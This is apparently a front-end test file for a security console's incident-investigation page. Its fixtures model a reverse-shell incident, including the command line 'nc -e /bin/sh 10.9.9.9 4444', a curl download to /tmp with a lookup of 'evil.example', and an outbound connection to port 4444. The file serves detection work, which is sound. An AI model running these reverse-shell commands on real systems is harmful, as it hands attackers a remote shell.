import { screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { describe, expect, it } from 'vitest';
import type { BehaviorChain } from '../../api/behavior';
import type { IncidentStory, StoryNode } from '../../api/story';
import { alertFixture } from '../../test/fixtures';
import { apiError, installFetch, json, sessionRoutes } from '../../test/mockFetch';
import { renderApp } from '../../test/render';
import { storyOrder, windowToCover } from './IncidentStoryPage';

const G_SSHD = '5e6f7a8b:100:50';
const G_BASH = '5e6f7a8b:200:900';
const G_NC = '5e6f7a8b:300:950';
const G_SH = '5e6f7a8b:400:990';
const G_CURL = '5e6f7a8b:500:995';

const CHAIN: BehaviorChain = {
  v: 1,
  truncated: false,
  steps_total: 3,
  steps: [
    { n: 1, step: 'download', kind: 'file_write', seq: 1, ts: '2026-11-16T12:00:00.100000000Z', pid: 4242, count: 1, evidence: { path: '/tmp/x' } },
    { n: 2, step: 'chmod', kind: 'file_chmod', seq: 2, ts: '2026-11-16T12:00:00.300000000Z', pid: 4243, count: 2 },
    { n: 3, step: 'exec', kind: 'process_start', seq: 3, ts: '2026-11-16T12:00:01.600000000Z', pid: 4244, count: 1 },
  ],
};

const empty = { items: [], total: 0, truncated: false };

function node(overrides: Partial<StoryNode>): StoryNode {
  return {
    guid: G_NC,
    parent_guid: G_BASH,
    relation: 'root',
    level: 0,
    source: 'telemetry',
    link_to_parent: 'guid',
    pid: 300,
    ppid: 200,
    path: '/usr/bin/nc',
    cmdline: 'nc -e /bin/sh 10.9.9.9 4444',
    uid: '1000',
    user: '',
    start: '2026-11-16T12:00:00Z',
    end: '2026-11-16T12:00:20Z',
    end_reason: 'pid_reused',
    event_id: 'e1',
    execs: 1,
    files: empty,
    network: empty,
    dns: empty,
    detections: empty,
    observations: empty,
    prevalence: { sha256: null, path: null, cmdline: null },
    ...overrides,
  };
}

function story(overrides: Partial<IncidentStory> = {}): IncidentStory {
  return {
    device_id: 'd1',
    hostname: 'web-01',
    alert: { id: 'a20', title: 'Reverse shell', severity: 'high', confidence: '', status: 'new', observed_at: null, event_id: 'e', chain: null },
    root: G_NC,
    found: true,
    window: { from: '2026-11-16T06:00:00Z', to: '2026-11-16T18:00:00Z' },
    prevalence_window: { from: '2026-10-17T12:00:00Z', to: '2026-11-16T12:00:00Z' },
    limits: { ancestors: 16, depth: 4, nodes: 150, window_hours: 6, items: 20, prevalence_days: 30 },
    truncated: { ancestors: false, nodes: false, depth: true, items: false },
    nodes: [
      node({ guid: G_SSHD, parent_guid: '', relation: 'ancestor', level: -2, source: 'lineage', pid: 100, path: '/usr/sbin/sshd', cmdline: 'sshd', start: null }),
      node({ guid: G_BASH, parent_guid: G_SSHD, relation: 'ancestor', level: -1, pid: 200, path: '/usr/bin/bash', cmdline: 'bash -i' }),
      node({
        files: {
          items: [
            { event_id: 'f1', observed_at: '2026-11-16T12:00:05Z', link: 'pid_window', exe: '/usr/bin/nc', exe_match: true, action: 'write', target_path: '/tmp/payload', dest_path: '', count: 1 },
            { event_id: 'f2', observed_at: '2026-11-16T12:00:06Z', link: 'pid_window', exe: '/usr/bin/cron', exe_match: false, action: 'write', target_path: '/tmp/odd', dest_path: '', count: 1 },
          ],
          total: 7,
          truncated: true,
        },
        detections: {
          items: [
            {
              event_id: 'd1', observed_at: '2026-11-16T12:00:05Z', link: 'guid', external_id: 'c-1', name: 'Reverse shell', severity: 'high',
              policy_id: 'P', rule_id: '', threat_source: '', mitre: ['T1059'], sha256: '', exe: '/usr/bin/nc', cmdline: '', confidence: '',
              alert_id: 'a20', alert_status: 'new',
            },
          ],
          total: 1,
          truncated: false,
        },
        prevalence: {
          sha256: { value: 'ef'.repeat(32), hosts: 1, occurrences: 1 },
          path: { value: '/usr/bin/nc', hosts: 2, occurrences: 3 },
          cmdline: { value: 'nc -e /bin/sh 10.9.9.9 4444', hosts: 2, occurrences: 2 },
        },
      }),
      node({
        guid: G_SH, parent_guid: G_NC, relation: 'descendant', level: 1, pid: 400, path: '/bin/sh', cmdline: 'sh',
        network: {
          items: [
            { event_id: 'n1', observed_at: '2026-11-16T12:00:07Z', link: 'pid_window', exe: '/bin/sh', exe_match: true, direction: 'out', protocol: 'tcp', remote_address: '10.9.9.9', remote_port: 4444, local_port: 5000, sni: '', count: 1, bytes_sent: 10, bytes_received: 20 },
          ],
          total: 1,
          truncated: false,
        },
        observations: {
          items: [
            {
              observed_at: '2026-11-16T12:00:08Z', event_id: 'o1', link: 'guid', sha256: '', detection_id: 'bhv-aabbccddeeff0011', rule_id: 'OEDR-BHV-0002',
              rule_version: 1, rule_title: 'Arquivo baixado e executado', severity: 'high', confidence: 'medium', mitre: [], mitre_primary: '',
              mitre_tactics: [], mode: 'shadow', action: '', scope: 'host', first_ts: '', last_ts: '', pack: '', path: '', process_guid: G_SH,
              parent_guid: '', chain: CHAIN, chain_rejected: '',
            },
          ],
          total: 1,
          truncated: false,
        },
      }),
      node({
        guid: G_CURL, parent_guid: G_SH, relation: 'descendant', level: 2, pid: 500, path: '/usr/bin/curl', cmdline: 'curl -o /tmp/x',
        dns: { items: [{ event_id: 'q1', observed_at: null, link: 'pid_window', exe: '/usr/bin/curl', exe_match: true, query: 'evil.example', query_type: 'A', resolver: '', count: 1 }], total: 1, truncated: false },
        detections: {
          items: [
            {
              event_id: 'd2', observed_at: '2026-11-16T12:00:09Z', link: 'guid', external_id: 'c-2', name: 'Arquivo baixado e executado', severity: 'medium',
              policy_id: 'OEDR-BHV-0002', rule_id: 'OEDR-BHV-0002', threat_source: 'behavioral', mitre: [], sha256: '', exe: '', cmdline: '',
              confidence: 'high', alert_id: 'a21', alert_status: 'in_progress',
            },
          ],
          total: 1,
          truncated: false,
        },
      }),
    ],
    ...overrides,
  };
}

function alertDetail(summary: Record<string, unknown>) {
  return { ...alertFixture(20, { summary }), notes: [], history: [], raw: {}, context: null };
}

describe('História do incidente', () => {
  it('opens from the detection and shows the tree, the ties, the prevalence and the confidence apart from the severity', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20', () => json(200, alertDetail({ pid: 300, exe: '/usr/bin/nc', process_guid: G_NC }))],
      ['GET', '/api/alerts/a20/incident-story', () => json(200, story())],
    ]);
    renderApp('/alerts/a20');
    // the investigation is a tab of the detection; the list is the textual view of the same story
    await user.click(await screen.findByRole('tab', { name: 'Investigação' }));
    await user.click(await screen.findByRole('radio', { name: 'Lista' }));
    const tree = await screen.findByRole('list', { name: 'História do incidente' });
    // ancestors from the root down, then the process and its descendants depth first
    const cards = within(tree).getAllByLabelText(/^Processo /);
    expect(cards.map((c) => c.getAttribute('aria-label'))).toEqual([
      'Processo /usr/sbin/sshd',
      'Processo /usr/bin/bash',
      'Processo /usr/bin/nc',
      'Processo /bin/sh',
      'Processo /usr/bin/curl',
    ]);
    expect(within(cards[0]).getByText('da cadeia do alerta')).toBeInTheDocument();
    const nc = cards[2];
    expect(nc).toHaveAttribute('aria-current', 'true');
    expect(within(nc).getByText('Hash: 1 host · 1 ocorrência')).toBeInTheDocument();
    expect(within(nc).getByText('Imagem: 2 hosts · 3 ocorrências')).toBeInTheDocument();
    expect(within(nc).getByText('Linha de comando: 2 hosts · 2 ocorrências')).toBeInTheDocument();
    // a detection without a rule confidence says so, next to its severity
    const ncDetections = within(nc).getByRole('list', { name: 'Detecções' });
    expect(within(ncDetections).getByText('Alta')).toBeInTheDocument();
    expect(within(ncDetections).getByText('confiança não informada')).toBeInTheDocument();
    expect(within(ncDetections).getByRole('link', { name: 'Reverse shell' })).toHaveAttribute('href', '/alerts/a20');
    // files tied by pid + window (weak), cut by the item limit, with the reused-pid hint
    expect(within(nc).getByText('Arquivos (2 de 7)')).toBeInTheDocument();
    const files = within(nc).getByRole('list', { name: 'Arquivos' });
    expect(within(files).getAllByText('associado')).toHaveLength(2);
    expect(within(files).getByText('executável diferente')).toBeInTheDocument();
    // the observation's chain with steps, events and times; its confidence apart from the severity
    const sh = cards[3];
    expect(within(sh).getByText('confiança Média')).toBeInTheDocument();
    expect(within(sh).getByText('3 passos · 4 eventos · 1,5 s do primeiro ao último')).toBeInTheDocument();
    expect(within(sh).getByText('(+200 ms)')).toBeInTheDocument();
    expect(within(sh).getByText('10.9.9.9:4444')).toBeInTheDocument();
    // the L2 alert of curl carries the rule's confidence
    expect(within(cards[4]).getByText('confiança Alta')).toBeInTheDocument();
    expect(within(cards[4]).getByText('evil.example')).toBeInTheDocument();
    // what the bounds cut is said, and the bounds are query parameters
    expect(screen.getByRole('status')).toHaveTextContent('há descendentes abaixo de 4 níveis');
    await user.selectOptions(screen.getByLabelText('Níveis de descendentes'), '8');
    const last = mock.to('GET', '/api/alerts/a20/incident-story').at(-1);
    expect(last?.query.get('depth')).toBe('8');
    expect(last?.query.get('nodes')).toBe('150');
  });

  it('says when the detection names no process guid', async () => {
    installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20/incident-story', () => apiError(409, 'no_process_guid')],
    ]);
    renderApp('/alerts/a20/story');
    expect(await screen.findByText(/não traz o guid do processo/)).toBeInTheDocument();
    expect(screen.getByRole('link', { name: /Voltar à detecção/ })).toHaveAttribute('href', '/alerts/a20');
  });

  it('opens from one process of the device by guid', async () => {
    const mock = installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/devices/d1/incident-story', () => json(200, story({ alert: null, root: G_SH }))],
    ]);
    renderApp(`/devices/d1/story?guid=${encodeURIComponent(G_SH)}&at=2026-11-16T12:00:00Z&view=list`);
    expect(await screen.findByRole('list', { name: 'História do incidente' })).toBeInTheDocument();
    const call = mock.to('GET', '/api/devices/d1/incident-story')[0];
    expect(call.query.get('guid')).toBe(G_SH);
    expect(call.query.get('at')).toBe('2026-11-16T12:00:00Z');
    expect(call.query.get('alert_id')).toBeNull();
  });

  it('the process tree links to the story of its process', async () => {
    installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/devices/d1', () => json(200, { id: 'd1', hostname: 'web-01', os: 'linux' })],
      [
        'GET',
        '/api/devices/d1/process-tree',
        () => json(200, { key: 'guid', process: { event_id: 'e', observed_at: null, columns: { pid: '300', path: '/usr/bin/nc', process_guid: G_NC } }, ancestors: [], children: [], lineage: [] }),
      ],
    ]);
    renderApp(`/devices/d1?tab=processes&guid=${encodeURIComponent(G_NC)}&alert=a20`);
    const link = await screen.findByRole('link', { name: 'História do incidente' });
    expect(link.getAttribute('href')).toBe(`/devices/d1/story?guid=${encodeURIComponent(G_NC)}&alert=a20`);
  });

  it('is for analysts', async () => {
    const mock = installFetch([...sessionRoutes('viewer')]);
    renderApp('/alerts/a20/story');
    expect((await screen.findAllByText(/analista/i)).length).toBeGreaterThan(0);
    expect(mock.to('GET', '/api/alerts/a20/incident-story')).toHaveLength(0);
  });
});

describe('Detecção L2/W2: cadeia comportamental e confiança', () => {
  it('shows the revalidated chain step by step and the confidence apart from the severity', async () => {
    installFetch([
      ...sessionRoutes('analyst'),
      [
        'GET',
        '/api/alerts/a20',
        () =>
          json(
            200,
            alertDetail({
              pid: 4244,
              exe: '/tmp/x',
              process_guid: G_CURL,
              behavior: { mode: 'alert', rule_version: '2', rule_title: 'Arquivo baixado e executado', confidence: 'medium', chain: CHAIN },
            }),
          ),
      ],
    ]);
    renderApp('/alerts/a20');
    const card = (await screen.findByRole('heading', { name: 'Cadeia comportamental' })).closest('section') ?? document.body;
    const steps = within(card as HTMLElement).getByRole('list', { name: 'Cadeia passo a passo' });
    expect(within(steps).getAllByRole('listitem')).toHaveLength(3);
    expect(within(steps).getByText('Arquivo escrito')).toBeInTheDocument();
    expect(within(steps).getByText('(+1,5 s)')).toBeInTheDocument();
    expect(screen.getAllByText('confiança Média').length).toBeGreaterThan(0);
  });

  it('a detection without a rule confidence says "não informada"', async () => {
    installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20', () => json(200, alertDetail({ pid: 1 }))],
      ['GET', '/api/alerts/a20/incident-story', () => apiError(409, 'no_process_guid')],
    ]);
    renderApp('/alerts/a20');
    expect(await screen.findByText('confiança não informada')).toBeInTheDocument();
    expect(screen.queryByRole('heading', { name: 'Cadeia comportamental' })).toBeNull();
    // no guid: the investigation tab is still there, and says why instead of the action silently missing
    await userEvent.setup().click(screen.getByRole('tab', { name: 'Investigação' }));
    expect(await screen.findByText(/não traz o guid do processo/)).toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Abrir a árvore de processos pelo PID 1' })).toHaveAttribute(
      'href',
      expect.stringContaining('/devices/d1?tab=processes&pid=1'),
    );
  });
});

describe('História: o evento que abriu a história', () => {
  const trigger = {
    event_id: 'det-1',
    observed_at: '2026-11-16T19:00:00Z',
    link: 'guid' as const,
    external_id: 'x1',
    name: 'Reverse shell',
    severity: 'high',
    policy_id: 'P1',
    rule_id: '',
    threat_source: '',
    mitre: [],
    sha256: '',
    exe: '/usr/bin/nc',
    cmdline: '',
    confidence: '' as const,
    alert_id: 'a20',
    alert_status: 'new',
    trigger: true,
    outside_window: false,
  };
  const late = (extra: Partial<IncidentStory> = {}): IncidentStory =>
    story({
      alert: { id: 'a20', title: 'Reverse shell', severity: 'high', confidence: '', status: 'new', observed_at: '2026-11-16T19:00:00Z', event_id: 'det-1', chain: null },
      window: { from: '2026-11-16T13:00:00Z', to: '2026-11-17T01:00:00Z', anchor: 'alert', anchor_at: '2026-11-16T19:00:00Z' },
      before_window: true,
      truncated: { ancestors: false, nodes: false, depth: false, items: false },
      trigger: { event_id: 'det-1', observed_at: '2026-11-16T19:00:00Z', node: G_NC, source: 'telemetry', in_window: true, reason: null },
      nodes: [node({ start: '2026-11-16T12:00:00Z', end_reason: 'window', detections: { items: [trigger], total: 1, truncated: false } })],
      ...extra,
    });

  it('shows the trigger first, marks it in its process and offers the window that reaches the process start', async () => {
    const user = userEvent.setup();
    const asked: string[] = [];
    installFetch([
      ...sessionRoutes('analyst'),
      [
        'GET',
        '/api/alerts/a20/incident-story',
        (req) => {
          asked.push(req.query.get('window_h') ?? '');
          return json(200, late());
        },
      ],
    ]);
    renderApp('/alerts/a20/story?view=list');
    const banner = await screen.findByRole('region', { name: 'Evento que abriu a história' });
    expect(within(banner).getByRole('link', { name: 'Reverse shell' })).toHaveAttribute('href', '/alerts/a20');
    expect(within(banner).getByText('evento na telemetria')).toBeInTheDocument();
    expect(within(banner).getByRole('link', { name: 'Eventos relacionados' })).toHaveAttribute(
      'href',
      '/investigation/events/det-1/related',
    );
    const detections = screen.getByRole('list', { name: 'Detecções' });
    expect(within(detections).getByText('abriu esta história')).toBeInTheDocument();
    expect(screen.getByText(/centrada na detecção/)).toBeInTheDocument();
    // the process started 7 h before the detection: said, with the smallest window that covers it
    expect(screen.getByText(/começou antes da janela/)).toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Ampliar a janela para 24 h' }));
    await waitFor(() => expect(asked).toContain('24'));
  });

  it('says when the trigger was rebuilt from the alert because the telemetry has no row', async () => {
    installFetch([
      ...sessionRoutes('analyst'),
      [
        'GET',
        '/api/alerts/a20/incident-story',
        () =>
          json(
            200,
            late({
              before_window: false,
              trigger: { event_id: 'det-1', observed_at: '2026-11-16T19:00:00Z', node: G_NC, source: 'alert', in_window: true, reason: 'not_in_telemetry' },
              nodes: [node({ detections: { items: [{ ...trigger, link: 'alert' }], total: 1, truncated: false } })],
            }),
          ),
      ],
    ]);
    renderApp('/alerts/a20/story?view=list');
    const banner = await screen.findByRole('region', { name: 'Evento que abriu a história' });
    expect(within(banner).getByText('reconstruído do alerta')).toBeInTheDocument();
    expect(within(banner).getByText(/A telemetria não tem a linha deste evento/)).toBeInTheDocument();
    expect(within(screen.getByRole('list', { name: 'Detecções' })).getByText('registro da detecção')).toBeInTheDocument();
    expect(screen.queryByText(/começou antes da janela/)).not.toBeInTheDocument();
  });
});

describe('windowToCover', () => {
  it('picks the smallest window that reaches the process start, and none when the current one already does', () => {
    const base = story({
      window: { from: '2026-11-16T13:00:00Z', to: '2026-11-17T01:00:00Z', anchor: 'alert', anchor_at: '2026-11-16T19:00:00Z' },
      nodes: [node({ start: '2026-11-16T12:00:00Z' })],
    });
    expect(windowToCover(base)).toBe(24);
    expect(windowToCover({ ...base, limits: { ...base.limits, window_hours: 24 } })).toBeNull();
    expect(windowToCover({ ...base, nodes: [node({ start: '2026-11-10T12:00:00Z' })] })).toBe(72);
    expect(windowToCover({ ...base, window: { from: base.window.from, to: base.window.to } })).toBeNull();
  });
});

describe('storyOrder', () => {
  it('nests the descendants under their parent, children after their parent', () => {
    const order = storyOrder(story().nodes).map(({ node: n, indent }) => [n.path, indent]);
    expect(order).toEqual([
      ['/usr/sbin/sshd', 0],
      ['/usr/bin/bash', 1],
      ['/usr/bin/nc', 2],
      ['/bin/sh', 3],
      ['/usr/bin/curl', 4],
    ]);
  });
});
